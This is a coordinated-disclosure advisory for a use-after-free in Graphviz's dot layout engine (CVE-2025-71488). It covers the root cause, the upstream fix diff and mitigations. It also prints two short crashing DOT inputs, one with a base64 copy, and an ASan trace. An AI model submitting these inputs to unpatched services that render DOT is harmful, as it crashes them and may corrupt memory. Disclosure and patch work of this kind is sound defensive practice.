# Graphviz: Use-After-Free via `flat_limits()` in Flat Edge Processing

- **Advisory ID:** MCSAID-2025-024
- **CVE ID:** [CVE-2025-71488](https://www.cve.org/CVERecord?id=CVE-2025-71488)
- **Reported:** 2025-10-29
- **Published:** 2026-12-22
- **Severity:** High (CVSS 7.8 – CVSS:3.1/AV:L/AC:L/PR:N/UI:R/S:U/C:H/I:H/A:H)
- **CVSS 4.0:** 8.5 (CVSS:4.0/AV:L/AC:L/AT:N/PR:N/UI:P/VC:H/VI:H/VA:H/SC:N/SI:N/SA:N)
- **Vulnerability type:** Use-after-free / out-of-bounds heap access leading to denial of service and potential memory corruption
- **Current state:** Fix released by vendor in Graphviz 16.1.1
- **Exploitation:** Easy, not seen in the wild
- **Software:** [Graphviz](https://gitlab.com/graphviz/graphviz)
- **CWE:** [CWE-416: Use After Free](https://cwe.mitre.org/data/definitions/416.html)
- **Discovered by:** Vlatko Kosturjak of Marlink Cyber

---

## Summary

Graphviz before 16.1.1 contains an invalid heap access in the flat edge handling of the `dot` layout engine. A labeled flat edge needs a slot for its label in the rank above the edge. For edges on rank 0, `flat_edges()` (`lib/dotgen/flat.c`) is supposed to create an additional rank `-1` first, but it only checks one of the two edge lists in which such edges can be stored. If the labeled edge is found only in the other list, rank `-1` is never created and `flat_limits()` reads the rank table one element before its start. AddressSanitizer reports the access as a heap use-after-free, because the memory in front of the rank table belongs to an unrelated, already freed allocation.

A 63-byte DOT file triggers the issue. It crashes `dot` and applications that use `libgvc`, and the code goes on to use the bogus rank record, so heap memory corruption cannot be ruled out.

---

## Affected Versions

| Version | Status |
|---------|--------|
| Graphviz < 16.1.1 | Vulnerable |
| git master at commit `730974fb9ac4` (tested) | Vulnerable |
| Graphviz 16.1.1 and later | Fixed |

The CVE record lists all Graphviz versions before 16.1.1 as affected. According to the upstream fix, the defect was introduced when the flat edge processing loop was extended to also consider edges stored in `ND_other` without extending the preparation loop in the same way. Upstream notes that it was found by fuzzing and that no legitimate graph is known to trigger it.

---

## Impact

An attacker who can get a crafted DOT file processed by the `dot` layout engine can make it treat memory in front of the rank table as a rank record. The record's node array pointer and node count are read from freed or unrelated heap memory and are then used by the code that places the label's virtual node. This crashes the process (denial of service) or corrupts heap memory, with potential impact on integrity and confidentiality. Code execution has not been demonstrated.

---

## Exploitation

Exploitation requires that a victim, or an automated service, lays out an attacker-supplied graph with the `dot` layout engine (the default engine of the `dot` command). No special command-line options, privileges or configuration are needed. The reproducers are 58 and 63 bytes long.

Typical exposure points are services and tools that render user-supplied DOT: documentation generators, wiki and issue-tracker plugins, CI pipelines, diagram-as-code tooling and any application that calls `gvLayout()`/`gvLayoutJobs()` from `libgvc` on untrusted input. We are not aware of exploitation in the wild.

---

## Details

### Root cause

`flat_node()` reserves space for the label of a non-adjacent flat edge in the rank above the edge. `flat_limits()` computes the position in that rank:

`lib/dotgen/flat.c` ([Graphviz 16.1.0, lines 104–112](https://gitlab.com/graphviz/graphviz/-/blob/16.1.0/lib/dotgen/flat.c#L104-L112)):

```c
static int flat_limits(graph_t * g, edge_t * e)
{
    int lnode, rnode, r, bounds[4], lpos, rpos, pos;
    node_t **rank;

    r = ND_rank(agtail(e)) - 1;
    rank = GD_rank(g)[r].v;
    lnode = 0;
    rnode = GD_rank(g)[r].n - 1;
```

For an edge on rank 0, `r` is `-1`. This is only valid after `abomination()` has reallocated the rank table so that it starts at rank `-1`. `flat_edges()` decides whether that is necessary by scanning the nodes of rank 0, but only looks at their `ND_flat_in` lists:

`lib/dotgen/flat.c` ([Graphviz 16.1.0, lines 279–292](https://gitlab.com/graphviz/graphviz/-/blob/16.1.0/lib/dotgen/flat.c#L279-L292)):

```c
    if (GD_rank(g)[0].flat || GD_n_cluster(g) > 0) {
        bool found = false;
        for (i = 0; (n = GD_rank(g)[0].v[i]); i++) {
            for (size_t j = 0; (e = ND_flat_in(n).list[j]); j++) {
                if (ED_label(e) && !ED_adjacent(e)) {
                    abomination(g);
                    found = true;
                    break;
                }
            }
            if (found)
                break;
        }
    }
```

The loop that actually processes the edges also handles labeled flat edges that are stored in `ND_other`:

`lib/dotgen/flat.c` ([Graphviz 16.1.0, lines 309–328](https://gitlab.com/graphviz/graphviz/-/blob/16.1.0/lib/dotgen/flat.c#L309-L328)):

```c
                /* look for other flat edges with labels */
            for (size_t j = 0; j < ND_other(n).size; j++) {
                edge_t* le;
                e = ND_other(n).list[j];
                if (ND_rank(agtail(e)) != ND_rank(aghead(e))) continue;
                if (agtail(e) == aghead(e)) continue; /* skip loops */
                le = e;
                while (ED_to_virt(le)) le = ED_to_virt(le);
                ED_adjacent(e) = ED_adjacent(le);
                if (ED_label(e)) {
                    if (ED_adjacent(e)) {
                        const double lw = GD_flip(g) ? ED_label(e)->dimen.y : ED_label(e)->dimen.x;
                        ED_dist(le) = MAX(lw,ED_dist(le));
                    }
                    else {
                        reset = true;
                        flat_node(e);
                    }
                }
            }
```

A labeled, non-adjacent flat edge of a rank-0 node that is only present in `ND_other` therefore reaches `flat_node()` and `flat_limits()` without rank `-1` having been created, and `GD_rank(g)[-1]` is read from the memory preceding the rank table.

### Proof of Concept

The issue was found by fuzzing the `dot` layout engine. The minimized crashing input (`crash_14.dot`, reported in [#2756](https://gitlab.com/graphviz/graphviz/-/issues/2756)):

```dot
digraph{e[0=0]{rank=same;300;000;0}->000[0=0]300->000[label=0]}
```

The exact bytes of the input can be recreated from the base64 encoding attached to the report:

```bash
base64 -d > crash_14.dot <<'EOF'
ZGlncmFwaHtlWzA9MF17cmFuaz1zYW1lOzMwMDswMDA7MH0tPjAwMFswPTBdMzAwLT4wMDBbbGFi
ZWw9MF19
EOF
```

Command used to reproduce (ASan build of `dot`):

```bash
ASAN_OPTIONS='abort_on_error=1:symbolize=1:detect_leaks=0' LSAN_OPTIONS='detect_leaks=0' /htp/graphviz/graphviz-git/cmd/dot/.libs/dot_static -Kdot -Tdot /htp/graphviz/graphviz/afl/crashes/dedup/min/crash_14.dot
```

### ASan output

```
=================================================================
==2019124==ERROR: AddressSanitizer: heap-use-after-free on address 0x50f000000590 at pc 0x5b8c40fbdbd1 bp 0x7ffed4b27540 sp 0x7ffed4b27530
READ of size 8 at 0x50f000000590 thread T0
    #0 0x5b8c40fbdbd0 in flat_limits /htp/graphviz/graphviz-git/lib/dotgen/flat.c:108
    #1 0x5b8c40fbdbd0 in flat_node /htp/graphviz/graphviz-git/lib/dotgen/flat.c:150
    #2 0x5b8c40fbfefe in flat_edges /htp/graphviz/graphviz-git/lib/dotgen/flat.c:323
    #3 0x5b8c40f9e92a in dot_position /htp/graphviz/graphviz-git/lib/dotgen/position.c:133
    #4 0x5b8c40f6481c in dotLayout /htp/graphviz/graphviz-git/lib/dotgen/dotinit.c:319
    #5 0x5b8c40f65896 in doDot /htp/graphviz/graphviz-git/lib/dotgen/dotinit.c:449
    #6 0x5b8c40f65896 in dot_layout /htp/graphviz/graphviz-git/lib/dotgen/dotinit.c:513
    #7 0x5b8c41099408 in gvLayoutJobs /htp/graphviz/graphviz-git/lib/gvc/gvlayout.c:84
    #8 0x5b8c40f62834 in main /htp/graphviz/graphviz-git/cmd/dot/dot.c:72
    #9 0x789530e2a1c9 in __libc_start_call_main ../sysdeps/nptl/libc_start_call_main.h:58
    #10 0x789530e2a28a in __libc_start_main_impl ../csu/libc-start.c:360
    #11 0x5b8c40f62604 in _start (/htp/graphviz/graphviz-git/cmd/dot/.libs/dot_static+0xca604) (BuildId: 5c82ba8b3599aa975efddde03f8b07d16c52fede)

0x50f000000590 is located 160 bytes inside of 173-byte region [0x50f0000004f0,0x50f00000059d)
freed by thread T0 here:
    #0 0x789531cfc4d8 in free ../../../../src/libsanitizer/asan/asan_malloc_linux.cpp:52
    #1 0x78953170efc3  (/lib/x86_64-linux-gnu/libfreetype.so.6+0x28fc3) (BuildId: e1eec2f609fd2091960008f7add70edb30d8d0dd)
    #2 0x78953170a11a  (/lib/x86_64-linux-gnu/libfreetype.so.6+0x2411a) (BuildId: e1eec2f609fd2091960008f7add70edb30d8d0dd)
    #3 0x78953170ae20  (/lib/x86_64-linux-gnu/libfreetype.so.6+0x24e20) (BuildId: e1eec2f609fd2091960008f7add70edb30d8d0dd)
    #4 0x7895316f9edd in FT_Load_Glyph (/lib/x86_64-linux-gnu/libfreetype.so.6+0x13edd) (BuildId: e1eec2f609fd2091960008f7add70edb30d8d0dd)
    #5 0x789531b6e29d  (/lib/x86_64-linux-gnu/libcairo.so.2+0xb229d) (BuildId: 9f9072c35b2fcc9bc570d133f2bbecb9fc367527)
    #6 0x789531b71c63  (/lib/x86_64-linux-gnu/libcairo.so.2+0xb5c63) (BuildId: 9f9072c35b2fcc9bc570d133f2bbecb9fc367527)
    #7 0x789531b2b478  (/lib/x86_64-linux-gnu/libcairo.so.2+0x6f478) (BuildId: 9f9072c35b2fcc9bc570d133f2bbecb9fc367527)
    #8 0x789531b2b6de in cairo_scaled_font_glyph_extents (/lib/x86_64-linux-gnu/libcairo.so.2+0x6f6de) (BuildId: 9f9072c35b2fcc9bc570d133f2bbecb9fc367527)
    #9 0x7895323a88e2  (/lib/x86_64-linux-gnu/libpangocairo-1.0.so.0+0x98e2) (BuildId: b63d867a50077977cd71c8a695a489520c32597c)
    #10 0x789532334b37 in pango_glyph_string_extents_range (/lib/x86_64-linux-gnu/libpango-1.0.so.0+0x1bb37) (BuildId: 9f8388fa44ff9de83e61f4df0dc48c1d1c4bb7a5)
    #11 0x78953234c3f2  (/lib/x86_64-linux-gnu/libpango-1.0.so.0+0x333f2) (BuildId: 9f8388fa44ff9de83e61f4df0dc48c1d1c4bb7a5)
    #12 0x78953234d5c7  (/lib/x86_64-linux-gnu/libpango-1.0.so.0+0x345c7) (BuildId: 9f8388fa44ff9de83e61f4df0dc48c1d1c4bb7a5)
    #13 0x789532342b85  (/lib/x86_64-linux-gnu/libpango-1.0.so.0+0x29b85) (BuildId: 9f8388fa44ff9de83e61f4df0dc48c1d1c4bb7a5)
    #14 0x789532342f81  (/lib/x86_64-linux-gnu/libpango-1.0.so.0+0x29f81) (BuildId: 9f8388fa44ff9de83e61f4df0dc48c1d1c4bb7a5)
    #15 0x78953234324e in pango_layout_get_size (/lib/x86_64-linux-gnu/libpango-1.0.so.0+0x2a24e) (BuildId: 9f8388fa44ff9de83e61f4df0dc48c1d1c4bb7a5)
    #16 0x78953234fdac  (/lib/x86_64-linux-gnu/libpango-1.0.so.0+0x36dac) (BuildId: 9f8388fa44ff9de83e61f4df0dc48c1d1c4bb7a5)
    #17 0x78953234277e in pango_layout_get_lines_readonly (/lib/x86_64-linux-gnu/libpango-1.0.so.0+0x2977e) (BuildId: 9f8388fa44ff9de83e61f4df0dc48c1d1c4bb7a5)
    #18 0x7895323a7b34  (/lib/x86_64-linux-gnu/libpangocairo-1.0.so.0+0x8b34) (BuildId: b63d867a50077977cd71c8a695a489520c32597c)
    #19 0x78953234ca74  (/lib/x86_64-linux-gnu/libpango-1.0.so.0+0x33a74) (BuildId: 9f8388fa44ff9de83e61f4df0dc48c1d1c4bb7a5)
    #20 0x78953234d5c7  (/lib/x86_64-linux-gnu/libpango-1.0.so.0+0x345c7) (BuildId: 9f8388fa44ff9de83e61f4df0dc48c1d1c4bb7a5)
    #21 0x789532342b85  (/lib/x86_64-linux-gnu/libpango-1.0.so.0+0x29b85) (BuildId: 9f8388fa44ff9de83e61f4df0dc48c1d1c4bb7a5)
    #22 0x789532342f81  (/lib/x86_64-linux-gnu/libpango-1.0.so.0+0x29f81) (BuildId: 9f8388fa44ff9de83e61f4df0dc48c1d1c4bb7a5)
    #23 0x78953234324e in pango_layout_get_size (/lib/x86_64-linux-gnu/libpango-1.0.so.0+0x2a24e) (BuildId: 9f8388fa44ff9de83e61f4df0dc48c1d1c4bb7a5)
    #24 0x78953234fdac  (/lib/x86_64-linux-gnu/libpango-1.0.so.0+0x36dac) (BuildId: 9f8388fa44ff9de83e61f4df0dc48c1d1c4bb7a5)
    #25 0x78953234308d  (/lib/x86_64-linux-gnu/libpango-1.0.so.0+0x2a08d) (BuildId: 9f8388fa44ff9de83e61f4df0dc48c1d1c4bb7a5)
    #26 0x5b8c4121ea5f in pango_textlayout /htp/graphviz/graphviz-git/plugin/pango/gvtextlayout_pango.c:250
    #27 0x5b8c410a6ba3 in gvtextlayout /htp/graphviz/graphviz-git/lib/gvc/gvtextlayout.c:43
    #28 0x5b8c411477a4 in textspan_size /htp/graphviz/graphviz-git/lib/common/textspan.c:97
    #29 0x5b8c410ed964 in storeline /htp/graphviz/graphviz-git/lib/common/labels.c:40

previously allocated by thread T0 here:
    #0 0x789531cfd9c7 in malloc ../../../../src/libsanitizer/asan/asan_malloc_linux.cpp:69
    #1 0x7895316ffaee  (/lib/x86_64-linux-gnu/libfreetype.so.6+0x19aee) (BuildId: e1eec2f609fd2091960008f7add70edb30d8d0dd)
    #2 0x789531708336  (/lib/x86_64-linux-gnu/libfreetype.so.6+0x22336) (BuildId: e1eec2f609fd2091960008f7add70edb30d8d0dd)
    #3 0x78953170b225  (/lib/x86_64-linux-gnu/libfreetype.so.6+0x25225) (BuildId: e1eec2f609fd2091960008f7add70edb30d8d0dd)
    #4 0x7895316f9edd in FT_Load_Glyph (/lib/x86_64-linux-gnu/libfreetype.so.6+0x13edd) (BuildId: e1eec2f609fd2091960008f7add70edb30d8d0dd)
    #5 0x789531b6e29d  (/lib/x86_64-linux-gnu/libcairo.so.2+0xb229d) (BuildId: 9f9072c35b2fcc9bc570d133f2bbecb9fc367527)
    #6 0x789531b71c63  (/lib/x86_64-linux-gnu/libcairo.so.2+0xb5c63) (BuildId: 9f9072c35b2fcc9bc570d133f2bbecb9fc367527)
    #7 0x789531b2b478  (/lib/x86_64-linux-gnu/libcairo.so.2+0x6f478) (BuildId: 9f9072c35b2fcc9bc570d133f2bbecb9fc367527)
    #8 0x789531b2b6de in cairo_scaled_font_glyph_extents (/lib/x86_64-linux-gnu/libcairo.so.2+0x6f6de) (BuildId: 9f9072c35b2fcc9bc570d133f2bbecb9fc367527)
    #9 0x7895323a88e2  (/lib/x86_64-linux-gnu/libpangocairo-1.0.so.0+0x98e2) (BuildId: b63d867a50077977cd71c8a695a489520c32597c)
    #10 0x789532334b37 in pango_glyph_string_extents_range (/lib/x86_64-linux-gnu/libpango-1.0.so.0+0x1bb37) (BuildId: 9f8388fa44ff9de83e61f4df0dc48c1d1c4bb7a5)
    #11 0x78953234c3f2  (/lib/x86_64-linux-gnu/libpango-1.0.so.0+0x333f2) (BuildId: 9f8388fa44ff9de83e61f4df0dc48c1d1c4bb7a5)
    #12 0x78953234d5c7  (/lib/x86_64-linux-gnu/libpango-1.0.so.0+0x345c7) (BuildId: 9f8388fa44ff9de83e61f4df0dc48c1d1c4bb7a5)
    #13 0x789532342b85  (/lib/x86_64-linux-gnu/libpango-1.0.so.0+0x29b85) (BuildId: 9f8388fa44ff9de83e61f4df0dc48c1d1c4bb7a5)
    #14 0x789532342f81  (/lib/x86_64-linux-gnu/libpango-1.0.so.0+0x29f81) (BuildId: 9f8388fa44ff9de83e61f4df0dc48c1d1c4bb7a5)
    #15 0x78953234324e in pango_layout_get_size (/lib/x86_64-linux-gnu/libpango-1.0.so.0+0x2a24e) (BuildId: 9f8388fa44ff9de83e61f4df0dc48c1d1c4bb7a5)
    #16 0x78953234fdac  (/lib/x86_64-linux-gnu/libpango-1.0.so.0+0x36dac) (BuildId: 9f8388fa44ff9de83e61f4df0dc48c1d1c4bb7a5)
    #17 0x78953234277e in pango_layout_get_lines_readonly (/lib/x86_64-linux-gnu/libpango-1.0.so.0+0x2977e) (BuildId: 9f8388fa44ff9de83e61f4df0dc48c1d1c4bb7a5)
    #18 0x7895323a7b34  (/lib/x86_64-linux-gnu/libpangocairo-1.0.so.0+0x8b34) (BuildId: b63d867a50077977cd71c8a695a489520c32597c)
    #19 0x78953234ca74  (/lib/x86_64-linux-gnu/libpango-1.0.so.0+0x33a74) (BuildId: 9f8388fa44ff9de83e61f4df0dc48c1d1c4bb7a5)
    #20 0x78953234d5c7  (/lib/x86_64-linux-gnu/libpango-1.0.so.0+0x345c7) (BuildId: 9f8388fa44ff9de83e61f4df0dc48c1d1c4bb7a5)
    #21 0x789532342b85  (/lib/x86_64-linux-gnu/libpango-1.0.so.0+0x29b85) (BuildId: 9f8388fa44ff9de83e61f4df0dc48c1d1c4bb7a5)
    #22 0x789532342f81  (/lib/x86_64-linux-gnu/libpango-1.0.so.0+0x29f81) (BuildId: 9f8388fa44ff9de83e61f4df0dc48c1d1c4bb7a5)
    #23 0x78953234324e in pango_layout_get_size (/lib/x86_64-linux-gnu/libpango-1.0.so.0+0x2a24e) (BuildId: 9f8388fa44ff9de83e61f4df0dc48c1d1c4bb7a5)
    #24 0x78953234fdac  (/lib/x86_64-linux-gnu/libpango-1.0.so.0+0x36dac) (BuildId: 9f8388fa44ff9de83e61f4df0dc48c1d1c4bb7a5)
    #25 0x78953234308d  (/lib/x86_64-linux-gnu/libpango-1.0.so.0+0x2a08d) (BuildId: 9f8388fa44ff9de83e61f4df0dc48c1d1c4bb7a5)
    #26 0x5b8c4121ea5f in pango_textlayout /htp/graphviz/graphviz-git/plugin/pango/gvtextlayout_pango.c:250
    #27 0x5b8c410a6ba3 in gvtextlayout /htp/graphviz/graphviz-git/lib/gvc/gvtextlayout.c:43
    #28 0x5b8c411477a4 in textspan_size /htp/graphviz/graphviz-git/lib/common/textspan.c:97
    #29 0x5b8c410ed964 in storeline /htp/graphviz/graphviz-git/lib/common/labels.c:40

SUMMARY: AddressSanitizer: heap-use-after-free /htp/graphviz/graphviz-git/lib/dotgen/flat.c:108 in flat_limits
==2019124==ABORTING
```

The 8-byte read of `GD_rank(g)[-1].v` hits a 173-byte block that was allocated and freed earlier by the text layout code, which is why the access is classified as heap-use-after-free rather than as an out-of-bounds read.

### Additional reproducers

The following reports are tracked under the same CVE record and are resolved by the same fix:

| Issue | ASan summary (as reported) |
|-------|----------------------------|
| [#2756](https://gitlab.com/graphviz/graphviz/-/issues/2756) | `heap-use-after-free lib/dotgen/flat.c:108 in flat_limits` |
| [#2748](https://gitlab.com/graphviz/graphviz/-/issues/2748) | `heap-use-after-free lib/dotgen/flat.c:108 in flat_limits` |

Input from [#2748](https://gitlab.com/graphviz/graphviz/-/issues/2748):

```dot
digraph{{rank=same	0[0=0]0->6[0=0]0->6[label=0]5->6[0=0]}}
```

Build and test platform: Ubuntu 24.04.3, Graphviz git master (commit `730974fb9ac4`), `dot_static` built with `-fsanitize=address`. Line numbers in the sanitizer output refer to that commit and can differ from the release source excerpts shown above.

---

## Mitigations

The fix makes the preparation loop consider the same edges as the processing loop, so rank `-1` is created whenever a labeled non-adjacent flat edge of a rank-0 node will be processed:

```diff
--- a/lib/dotgen/flat.c
+++ b/lib/dotgen/flat.c
@@ -286,6 +286,16 @@ flat_edges(graph_t * g)
 	    }
 	    if (found)
 		break;
+	    for (size_t j = 0; j < ND_other(n).size; j++) {
+		e = ND_other(n).list[j];
+		if (ED_label(e) && !ED_adjacent(e)) {
+		    abomination(g);
+		    found = true;
+		    break;
+		}
+	    }
+	    if (found)
+		break;
 	}
     }
 
```

The 16.1.1 changelog lists it as: "Inducing a labeled non-adjacent flat edge to/from a rank 0 node no longer causes `dot` to crash. #2756".

- Upstream fix: [`4e50c9abd08b`](https://gitlab.com/graphviz/graphviz/-/commit/4e50c9abd08b1ad5e17c2246d53ff9ab15a9b398) – dotgen flat_edges: fix: also decrement minrank when observing “other” edges
- Released in [Graphviz 16.1.1](https://gitlab.com/graphviz/graphviz/-/releases/16.1.1) (2026-11-08)

---

## Recommendations

- Upgrade to Graphviz 16.1.1 or later, or backport the upstream fix listed above.
- Do not run unpatched versions of `dot` (or applications embedding `libgvc`) on DOT files from untrusted sources.
- Where untrusted graphs must be rendered (web services, documentation and CI pipelines, wiki or chat integrations), run the layout in a separate, sandboxed and resource-limited process so that a crash or memory corruption cannot affect the calling application.

---

## Timeline

- 2025-10-29 – Vulnerability reported to the Graphviz maintainers (GitLab issues #2756, #2748)
- 2026-09-15 – Fix committed upstream (`4e50c9ab`); issue #2756 closed
- 2026-11-04 – Issue #2748 closed
- 2026-11-08 – Graphviz 16.1.1 released with the fix
- 2026-12-17 – CVE-2025-71488 published (CNA: VulnCheck)
- 2026-12-22 – Public advisory released

---

## References

- GitLab issue: [#2756 – AddressSanitizer: heap-use-after-free lib/dotgen/flat.c:108 in flat_limits](https://gitlab.com/graphviz/graphviz/-/issues/2756)
- GitLab issue: [#2748 – AddressSanitizer: heap-use-after-free lib/dotgen/flat.c:108 in flat_limits](https://gitlab.com/graphviz/graphviz/-/issues/2748)
- Upstream fix: [dotgen flat_edges: fix: also decrement minrank when observing “other” edges](https://gitlab.com/graphviz/graphviz/-/commit/4e50c9abd08b1ad5e17c2246d53ff9ab15a9b398)
- Release: [Graphviz 16.1.1](https://gitlab.com/graphviz/graphviz/-/releases/16.1.1)
- CVE record: [CVE-2025-71488](https://www.cve.org/CVERecord?id=CVE-2025-71488)
- VulnCheck advisory: [Graphviz before 16.1.1 Use-After-Free via flat_limits in dot Flat Edge Processing](https://www.vulncheck.com/advisories/graphviz-before-16.1.1-use-after-free-via-flat-limits-in-dot-flat-edge-processing)
- Marlink Cyber Security Advisory: [MCSAID-2025-024](https://github.com/marlinkcyber/advisories/blob/main/advisories/MCSAID-2025-024-graphviz-use-after-free-flat-limits.md)
- Software: [Graphviz](https://gitlab.com/graphviz/graphviz)
